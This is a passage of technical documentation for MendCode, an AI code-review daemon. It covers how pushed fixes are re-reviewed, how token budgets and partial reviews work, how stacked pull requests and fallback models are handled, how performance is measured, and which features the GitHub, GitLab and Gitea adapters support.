`phases.max_rounds_without_progress` (`no_progress`, in rounds), and `fix.max_rounds` caps the loop.

#### Review the pushed fix

After a push the job reviews the head it pushed, incrementally (only the fix's commits,
from the last reviewed head), and that review resolves the threads of the findings the fix removed. GitHub reports a pushed head a
few seconds late, so the job first waits for GitHub to report it (reads at once and after 1, 2, 4, 8 and 15 s). A round counts as
resolving findings only when that review ran: when GitHub still reports the old head after about 30 s, the job ends `failed` with
`the fix … was pushed but not reviewed: GitHub still reported … as the head after 30 s …` and the findings it set out to fix listed
as not checked again (never `done`), and the watch takes the pushed head back as unseen, so the listing that reports it queues its
review like any push. When the head moved past the fix (someone pushed on top), the job ends `stale` and that head's own review
covers the fix's commits.

#### Count only findings the re-check closed

That review re-checks the findings the round set out to fix with the published
ones, in every file the fix changed, so a fix that inserts the missing line next to the flagged one (the flagged line itself only
moves) is checked like one that rewrites it. The round counts as resolving exactly the findings the re-check found fixed; the others
stay open beside whatever the review found new: `fix-loop` fixes them in its next round, and `fix-once` (or a loop at
`fix.max_rounds`) ends `failed` with the stop naming them, such as `1 confirmed finding still open (cancel.ts:8)`, never `done`. A
re-check that fails resolves nothing. Before, a round counted every finding it set out to fix as resolved when the review of the
fix found nothing new, so an inserted fix ended `done` with its thread open (seen live).

#### Fix commit messages

A fix commit's subject is at most 72 characters, cut at a word. A `fix.mode` commit is named after the finding
it fixes (or `fix: address N confirmed findings of MendCode's review`) and its body says it is the automatic fix mode
(`fix.mode: fix-once`) and lists the findings; an `@mendcode fix` commit is named after the request and its body names the commenter
and links the comment. The fix session's prompt says the same: an automatic fix is not presented as someone's `@mendcode fix`. Both
kinds of fix session are told the repository's review language (`template.language`), since what they write is public too.

#### Take over and release a fix session

Taking a job over gives you its fix session: the job is paused with `control: user`, no automatic fix or push runs, a second
take-over is refused with who holds it, and only the holder releases it (back to `pending`, resuming from its checkpoint). A round
the take-over interrupted before its push is recorded as `interrupted` with its kept commit and does not count against
`fix.max_rounds` or the no-progress guard. After the release the job does not announce its review again; it says it continues
(`fix mode fix-once continues after the take-over was released: the kept fix … is pushed to the branch; the interrupted round is not
counted`), pushes that kept commit with the same checks as any push (or keeps it, when pushing is not allowed), and reviews the
pushed head. When the kept fix no longer applies (its ref is gone, or the branch moved off the head it was made on) the round is
redone with a new fix session.

### Stages

Status: in the daemon. Each run plans its stages from its effective config and the change, and the decisions are kept on the job's
checkpoint.

| `phases.mode` | Stages |
|---|---|
| `none` | No visible stages; the job still moves through its operational states. |
| `fixed` | `phases.list` as given. |
| `dynamic` | Default: discovery, analysis, corroboration, fix when enabled, validation, plus stages chosen from evidence: `migrations`, `security`, `contracts`, `stack`. |

Each added or skipped stage is recorded on the job with its reason: "`db/migrations/0042_users.sql` is a migration or schema path".

A stage is instructions, never new tools or permissions. A list cannot remove the verify pass or closing gate; an invalid list falls back to preset stages and says why.

Validation is a deterministic gate: incomplete, unverified, a failing check or an open confirmed finding is never `done`.

### Stacked pull requests

Status: in the daemon. Each poll builds the stack graph. A parent's new head revalidates its children (trigger `stack`). A child's
run starts at its parent's head, and findings the parent already reported are left out.

A PR whose base branch is another open PR's head branch is stacked on it. The graph comes from the provider's open PRs, never from commit ancestry.

A child is reviewed on its own commits, from its parent's head, so the parent's changes are not reviewed twice.

- A parent update, rebase, retarget, merge or close marks the child and its descendants for revalidation.
- A finding shared with the parent (same path, code line, category and summary, wherever the line moved) is the parent's; its fix belongs on the parent's branch.
- Findings keep their identity across new SHAs: moved, `needs-recheck` when their line changed, `deleted`.
- A cycle or ambiguous parent is reported; the PR is reviewed against its base.

MendCode never restacks. It says what to run (`gt restack` or `git rebase --onto …`) and which files would conflict.

### Fallback models

`fallback_models` lists models a review moves to when its own model fails with a provider error or is unavailable (`the model does not exist`, a server error). It is base branch only, empty by default.

It never moves for:

- A quota or rate limit: `budget.on_quota` decides those, unchanged.
- A stalled turn.
- The token cap or a stopped turn.

Each entry must be in the model list you allow and on the reviewer's own engine and provider. An entry that is not is skipped, and the review details say why.

The move happens before a session has answered anything, so no conversation changes model half way. Sessions after it start on the fallback.

The review details read `Model: reviewed by fallback model X after the reviewer's own model failed (…)`. A review that needed none says nothing.

### Budgets, quotas and accounting

When a review stops at its budget, the session says why. Use `/pr review <n>` to [continue a partial review](#a-review-that-reaches-the-cap). The daemon also accepts `job-retry` with a reason for a `checkpointed` job. If only verification remains, it reuses the candidates without repeating the review pass.

The policy on the base branch at that moment applies, including any budget increase. A quota or
rate limit with `on_quota: wait` puts the job in `waiting` until the reset and then resumes the same way. Every model turn is
recorded in `accounting.json`, under purpose `resume` for a resumed verify pass.

The cap a review actually gets scales with its diff: `min(tokens_per_pr, 150,000 + tokens_per_diff_token x diff tokens)`, so a
one-commit review cannot spend a whole-PR allowance. It is enforced inside a model turn too: a turn whose reported tokens reach
what is left of the review pass's share (80%) or of the verify budget is cancelled, and the review ends as incomplete ("stopped at
the token budget") with its checkpoint, instead of finishing the turn first; the review then closes as a partial one. A personal config can only
lower `tokens_per_diff_token`.

Before each call of the review pass (each part of a large diff) the reviewer checks that the rest of the diff fits what the pass has
left. Before the first call the floor is the diff's own size; after some parts, the rest is projected at what those parts really
counted per diff token (a diff of numbers, such as JSON results, counts far more than its size suggests). A diff that cannot fit
is never sent ("Nothing was sent to a model"), and a rest that cannot fit stops before the next part instead of paying for it.
Both are budget stops with their checkpoint: raise `tokens_per_pr` and retry, and the review continues from the parts it has.

#### A review that reaches the cap

A review never ends without a result. When it reaches the cap, or the rest of the diff cannot fit under it, it makes one compact
closing check and publishes what it verified as a **partial** review:

- The closing check is one verify call over the strongest candidate findings it already has (the most severe first, at most 8). It
  reads the findings and the lines they cite, never the diff again, and never reviews another part. It has its own small limit,
  30,000 counted tokens on top of the cap (a turn is stopped after the request that passes it, so a little more can be counted); it
  is the only spending past `tokens_per_pr`. A closing that fails still closes: the candidates it could not judge are counted.
- Nothing unverified is published as a finding. The review says how many candidates were found but not verified.
- The post is headed `## MendCode partial review` and says first that it is partial: which files were reviewed and which were not,
  why (the cap, with the figures), and how to get the rest. It carries no head marker, so it is not a review of that head for the
  dedupe, for another reviewer's stand-down or for a hosted runner's state.
- The job stays `checkpointed` with the parts not reviewed and the candidates not verified. `/pr review <n>` (or `@mendcode
  review`) continues that same job from its checkpoint: only the missing parts are reviewed, candidates already verified are not
  judged again, and findings already posted are not posted twice. The continuation counts its own spending under the same cap, so it
  gets a fresh allowance; if it reaches the cap again it closes as a partial review again, with more covered. When it completes, the
  review is posted whole and the head counts as reviewed.
- `/pr review <n> full` drops the checkpoint and reviews the whole diff again; raising `budget.tokens_per_pr` lets a continuation
  finish in one go. A continuation that cannot review even one more part under the cap makes no progress, says so and posts
  nothing new. A review with no internal cap (`tokens_per_pr: null`) is never stopped by it.
- A stop by the provider's quota or a rate limit is not this: it waits or stops as before, and nothing is published until it
  resumes.

When the first pass says it could not review the change (a restriction on its tools or mode, files it could not read: the
`incomplete` key of its answer, or a summary that says "the review is incomplete" with no findings), the review ends there as
incomplete, with no verification, nothing published and a notice that says so. A caveat is not that: when the pass returned findings,
or a walkthrough of a change whose data files readers summarized, its `incomplete` text (summaries instead of data, no shell to run
tests) becomes a "Reviewer's note" in the summary and the review goes on to verify and publishes. The review prompt tells the pass
its tools read and search only and that summarized files are a complete way to review. A defect the first pass named that verification
ruled out is listed in the summary as ruled out, never as a finding.

#### Keep the limits separate

| Limit | Scope |
|---|---|
| `budget.tokens_per_pr` | MendCode's own cap per PR head, across review, verify, fix and resumed rounds; `null` is no internal cap. |
| `budget.context_tokens` | One call, not a total. |
| Provider's real quota | The provider's allowance. |
| Rate limit | The provider's request limit. |
| Fix-loop limits | The loop limits of the fix loop. |

Counted tokens are input not served from the provider's cache plus output; cached tokens are shown apart,
never converted. At the cap a review stops resumably with its candidates kept (never dropped, never published as a complete
review), and a resume verifies only those candidates, with no second review pass. A real quota waits for the reset the provider
names (`on_quota: wait`, within `max_wait_minutes`) or stops (`on_quota: stop`); a rate limit backs off a few times. There is no
third option: no other model, provider, API key or paid usage. Accounting (`<dir>/pr-review/accounting.json`) keeps every call's
reported input, output and cache figures per PR head, purpose and attempt, across restarts; a call with no report is counted as
unknown, never as zero.

#### Account for interrupted calls

A call that does not end normally is still accounted, with only what the source reported. A turn that fails, is cancelled or is
stopped as stalled keeps the usage its engine reported before it ended (a Claude Code turn cut short reports its partial usage)
and counts as one call without a full report (`unreported`). A call the daemon was running when it was killed is kept in the file
while it runs (`open`); the next start accounts each one left as `unreported` on its PR head and job, plus what its child session
recorded beyond the calls already counted for it. Claude Code reports usage at the end of a turn, so a turn killed with the daemon
usually stays unknown: it is shown as a call without a report, never as an estimate.

### Concurrency

Set `prReview.concurrency` with `settings.set` to choose how many reviews or `@mendcode` commands this device runs at once across every watched repository: 1 to 4, default 2.

This is a per-device setting, not a `review.yaml` key. The watch's queue is daemon-wide, so the value is this machine's capacity; repository config applies per review, and one repository cannot set another's limit.

- A config bundle never carries this machine setting to another device.
- A remote or peer client cannot set it.
- A change applies to the next start, without a restart.

The background job scheduler shared with Dream, loops and workflows also caps how many run: 2 in normal mode, 4 in high. Values above 2 take effect only there.

`/pr repos`, the `pr_review` tool's `status` action and `/reviews` show the device limit. `/pr list` lists the session's individual [PR watches](pr-watch.md), not repository reviews.

### Performance of MendCode's own pull requests

When the repository under review is MendCode itself (the checkout's root package is `mendcode` and holds `scripts/perf-attrib.ts`),
the daemon measures the pull request before the model pass: it runs `bun scripts/perf-attrib.ts --base <merge base> --cand <head>
--markdown` as a separate subprocess (the review model stays read-only and builds nothing), on the offline faux engine, so it uses no
model and no login. The table goes into the review's details and to the model as input, so a finding can cite its numbers; the only
model cost is the table's text. A review checkout without installed dependencies gets them from the lockfile first
(`bun install --frozen-lockfile`, as the script does for each build) and loses them again afterwards; a run that still fails is
reported by its error line.

- A total that rose (a process's footprint, CPU in a phase, or the bytes a session stores; the script exits 1) adds a critical
  `performance` finding on the first changed line of the code that can change cost. It is a rise only when the head's median of
  five alternating base/head sessions is above the measured noise, outside the base's own min..max and above a floor (footprint 3 MB,
  disk per session 1 KB, CPU 15% or 150 ms, whichever is larger), so one outlier sample never flags. A rise whose listed causes
  (heap bytes by constructor, native regions, stored tables) are less than a tenth of it, or a CPU rise with a few KB of cause and
  the same start-up modules, is a `nota` ("possible noise"), never a finding. The finding is "confirmed" only when a second
  measurement of the same pair (builds cached, sessions only) rises too; one that did not reproduce is dropped and said so in the
  details, and one whose second measurement could not finish is a minor, plausible finding that does not block.
  An incremental review measures its own increment (the last reviewed head against this head), not the whole pull request again,
  except while a measured rise is open (that measurement resolves it). Within the noise is no difference.
  On a later head no model re-checks that finding: the new measurement decides, and a head measured without a rise resolves it.
- An inner count that rose while no total did (JS heap objects, protected objects, heap bytes, JIT code, the binary's size) is a
  `nota`: it shows in the table and the model may cite it, but it is never a finding on its own.
- Without a table, the model is told so and reports a major finding when the change adds start-up, per-turn or per-frame work, a
  timer, a stored row or column, a dependency or an embedded asset and the pull request gives no before/after numbers.
- It runs only when the diff touches code, manifests or build scripts (`apps/`, `packages/`, `features/`, `package.json`, the lockfile,
  `scripts/build*`); a diff of docs, tests and fixtures alone is skipped. A head in a fork is never built; the review says so.
- It never blocks or fails a review. A timeout (20 minutes), a failed build or a missing `bun` leaves a note in the review:
  "Performance was not measured: <why>".
- A daemon runs one measurement at a time; a review that needs another waits for it. None runs while the computer is on battery, or when its power source cannot be read, and one that is
  running when the charger is unplugged stops within half a minute. The review goes on, says so in that note, and does not ask the
  pull request for numbers. (Battery is read on macOS and Linux.)
- Built binaries are cached per full commit id, platform and arch in `<data dir>/pr-review/perf/cache`: the newest two (a base and a head) are kept,
  anything older than three days or left half-written is removed after every run, and scratch directories are deleted at the end.
- `prReview.perfAttrib: false` (`settings.set`, on when unset) turns the phase off. Other repositories are never measured.

### Providers

The daemon picks the forge from the checkout's `origin`:

| Host | Adapter and login |
|---|---|
| github.com | `gh`, as described above. |
| gitlab.com, or a host whose name contains `gitlab` | GitLab's adapter: `glab api`, with glab's own login (`glab auth login`, or `GITLAB_TOKEN` read by glab). |
| codeberg.org, or a host whose name contains `gitea` or `forgejo` | Gitea / Forgejo adapter: REST `/api/v1`, token read from `GITEA_TOKEN` at each call, never stored. |

For a self-hosted instance on another host:

1. Name the forge in the checkout with `git config mendcode.forge gitlab` (or `gitea`).
2. For an ssh remote or another web port or scheme, set `git config mendcode.forgeUrl http://host:port`.

MendCode never reads, prints or stores a forge token itself.

On GitLab and Gitea the daemon runs the watch (the adapter lists the open PRs or MRs each poll; comments are read only on a PR
updated since the last read), reviews and their posts (one summary note or review plus inline comments, with the same head and
reviewer markers, so a head is never posted twice), the `@mendcode` commands with the same write-access rule (the adapter's
permission read), claims (one edited comment), and `@mendcode fix` pushes to the PR's branch, or a fork's when the PR allows
maintainer edits. What a forge lacks is said once in the `/pr watch-repo` answer, never skipped silently:

| Daemon feature | GitHub | GitLab | Gitea / Forgejo |
|---|---|---|---|
| Watch, review post, dedupe of a head, `@mendcode` commands, claims, fix push | yes | yes | yes |
| Resolve a fixed finding's thread | yes | yes | no: Forgejo has no API for it, and the adapter does not tell Gitea from Forgejo |
| Explain a failing check after a review | yes | no: no pipeline reader is wired | no: no Gitea Actions reader is wired |
| Hosted runner (`mendcode github run`) | yes | no: it is a GitHub Action | no: it is a GitHub Action |

Not read on GitLab or Gitea: linked issues. A personal reviewer's profile is kept under the `github` provider directory on every forge.

What each adapter really does (the platform never imitates a missing capability):

| Capability | GitHub | GitLab | Gitea / Forgejo |
|---|---|---|---|
| Inline comments on diff lines | yes | yes | yes |
| Suggested-change blocks | yes | yes | no |
| Resolve a thread when fixed | yes | yes | no |
| One review object with an event (COMMENT) | yes | no | yes |
| Requested reviewers | yes | yes | yes |
| Labels | yes | yes | yes |
| Draft state | yes | yes | yes |
| Push to a fork's branch when allowed | yes | yes | yes |
| Conditional list requests (ETag) | yes | no | no |
| Verified | contract (fixtures, not live) | live | live |

The GitHub row is the new adapter's; the daemon's own GitHub path is the one this page describes above and has been used live.
GitLab and Gitea are `live` because `MENDCODE_LIVE_FORGES=write bun scripts/live-forges.ts --forge gitlab|gitea --daemon` passed
against local GitLab CE 19.5.3 and Gitea 28.2.0 on 127.0.0.1 (2026-10-30): the daemon itself, with scripted review children and no
model, watched the repository, posted one review with an inline comment and a released claim for a new PR, posted nothing more for
the same head after two polls and a manual `/pr review`, refused a reader's `@mendcode pause` in the PR, and pushed and answered a
writer's `@mendcode fix`. Not run live at daemon level: a reply inside a diff thread, thread resolution, a push to a fork, and
Forgejo itself; those rest on the adapters' live checks (`scripts/live-forges.ts` without `--daemon`) and contract tests.
